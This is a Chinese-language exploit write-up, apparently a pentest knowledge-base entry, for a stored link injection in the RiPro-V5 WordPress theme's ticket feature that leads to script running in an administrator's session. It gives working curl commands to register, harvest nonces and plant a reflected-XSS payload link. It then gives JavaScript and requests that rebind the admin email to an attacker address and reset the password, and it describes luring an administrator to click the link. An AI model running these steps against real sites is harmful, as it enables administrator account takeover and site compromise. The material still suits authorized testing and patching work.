# RiPro-V5 10.5 工单 content 存储型链接注入 → wp-admin 工单编辑页裸 echo

## 一句话
低权 Subscriber 写工单，写侧只 `wp_kses_post`（`<a href="https://...">` 放行），wp-admin 工单编辑页对 content 裸 `echo`；管理员打开工单点一下正文链接，即跳到同主题已确认的 `/goto/?url=` 反射点并在**站点同源**执行任意 JS。

## 前置条件
- 目标为 WordPress + RiPro-V5 主题（`/wp-content/themes/ripro-v5/`、页面内联 `var zb = {...,"ajax_nonce":"..."}`）。
- 站点开放注册（`admin-ajax action=zb_user_register`，无验证码），能拿到一个 Subscriber 会话。
- 工单功能开启（`/user/ticket/` 可访问，`/wp-admin/admin-ajax.php action=zb_user_save_ticket` 存在）。
- 需要管理员**一次人工点击**（进 wp-admin 工单编辑页并点正文链接）。工单创建路径无 `wp_mail`/`zb_send_mail_msg`，所以零点击不成立。

## 白盒定位（判定是否同一机理的三处）
```php
// 1) 写侧：仅 kses，<a href> 属标准白名单会原样保留
// inc/template-ajax.php:880
$content = wp_kses_post(get_param('content'));

// 2) 存侧：wpdb->insert + %s 格式化，不做 HTML 处理
// ZB_Ticket::add()

// 3) 读侧（真正的汇点）：后台编辑页裸 echo，无 htmlspecialchars/esc_html
// admin/pages/ticket-edit.php:92
<td><div style=" background: #eee; padding: 10px; "><?php echo $Data->content;?></div></td>
```

## 复现步骤

### 0) 取低权会话 nonce
```bash
# 注册（若站点开放）：
curl -sS -X POST 'https://TARGET/wp-admin/admin-ajax.php' \
  --data 'action=zb_user_register&user_login=<u>&user_pass=<p>&user_email=<m>&nonce=<页面nonce>'
# 登录后 /user/ 页面内联 JS 里取：
curl -sS -b "$COOKIE" 'https://TARGET/user/' | grep -oE '"ajax_nonce":"[a-zA-Z0-9]+"'
```

### 1) 写入工单（payload 是**可点击链接**，不是 script 标签）
```bash
curl -sS -b "$COOKIE" -X POST 'https://TARGET/wp-admin/admin-ajax.php' \
  --data-urlencode 'action=zb_user_save_ticket' \
  --data-urlencode 'nonce=<NONCE>' \
  --data-urlencode 'type=1' \
  --data-urlencode 'title=MARK' \
  --data-urlencode 'content=<a href="https://TARGET/goto/?url=https%3A%2F%2Fx.example%3C%2Fscript%3E%3Cscript%3Edocument.title%3D1%3C%2Fscript%3E">MARK</a>'
```
期望：`HTTP 200` / `{"status":1,"msg":"工单提交成功，客服会尽快处理"}`，返回/列表里得到工单 id。
（同站有 per-user 频控：窗口内约 5 条，第 6 条 `{"status":0,"msg":"提交过于频繁，请稍后再试"}`。）

### 2) 回读判「写侧没编码」
```bash
curl -sS -b "$COOKIE" 'https://TARGET/user/ticket/?action=view&id=<ID>'
```
期望正文原样出现 `<a href="https://TARGET/goto/?url=...">MARK</a>`，href **未被实体化**（不是 `&lt;a href=`）。这份存储值就是后台编辑页 `:92` 裸 echo 的内容。

### 3) 验证链接落地会执行（缺这步就是误报）
```bash
curl -sS 'https://TARGET/goto/?url=https%3A%2F%2Fx.example%3C%2Fscript%3E%3Cscript%3Edocument.title%3D1%3C%2Fscript%3E' \
  -o goto_resp.html -w '%{http_code} %{size_download}\n'
grep -n '<script>document.title=1</script>' goto_resp.html
```
期望 200，正文出现 `<script>document.title=1</script>`；用真实/无头浏览器打开该 URL，`document.title` 变为 `1`（load 阶段即执行）。
> `/goto/` 的注入原理与判据见 kb `ripro-v5-goto-url-inline-script-close-tag-reflected-xss`（内联 `var html='...'` 里 `<` `>` 不实体化，`</script>` 断链）。

### 4) 投递
把工单 id 与标题留在列表里，诱导（或等）管理员在 wp-admin → 工单 → 编辑/回复中打开并点击正文链接。无邮件通知，不会自动触发。

## 后续链（可达性推断，真实管理员未触碰）
管理员点击后页面已是站点同源，JS 可：
```js
// a) 读管理员 nonce（/user/ 或任意前台页内联 var zb 对登录用户下发）
const n = (await (await fetch('/user/')).text()).match(/"ajax_nonce":"([a-z0-9]+)"/)[1];
// b) 改绑邮箱：handler update_new_email() 仅 valid_nonce_ajax + get_current_user_id + wp_update_user
await fetch('/wp-admin/admin-ajax.php', {method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},
  body:`action=zb_update_new_email&nonce=${n}&new_user_email=<attacker@example.com>`});
```
```bash
# c) 匿名发起找回，收信重置密码
curl -sS -X POST 'https://TARGET/wp-admin/admin-ajax.php' \
  --data 'action=zb_user_lostpwd&user_login=<admin_login>'
```
改绑与重置两步已在自建账号上等价实证；**管理员身份下的端到端触发未执行**（不接触真实管理员账号），评估报告里应标为「链可达、端到端未触发」。

## 判据
- 写侧回显 `status:1` 且回读 href 未实体化 → 存储型注入点成立。
- `/goto` URL 在浏览器 load 后 title 被改 → 真执行，不是纯反射误判。
- 后台 `:92` 无 `esc_html/htmlspecialchars` → 汇点成立（有源码时优先白盒确认，比盲猜 payload 快）。

## 已证否 / 边界（省时间）
- 直接塞 `<script>`、`onerror=`、`style=url(javascript:)`、`href="javascript:..."`：`wp_kses_post` 全剥，19 条变形矩阵见 kb `wordpress-wp_kses_post-对-19-种-mxss-协议-属性断出变形的净化效果-工单-content`，别再手搓。
- 零点击不可：kses 白名单内没有自动导航/自动执行标签（meta refresh / svg onload / img onerror 全灭）。
- 若站点在读侧加了 `esc_html`/`esc_attr`，或改走 REST 富文本过滤，此链即断。
- 影响面：同源执行 JS → 读登录态接口、以管理员身份发请求；本身不是服务端权限，不要拔高成 RCE/后台接管已达成。
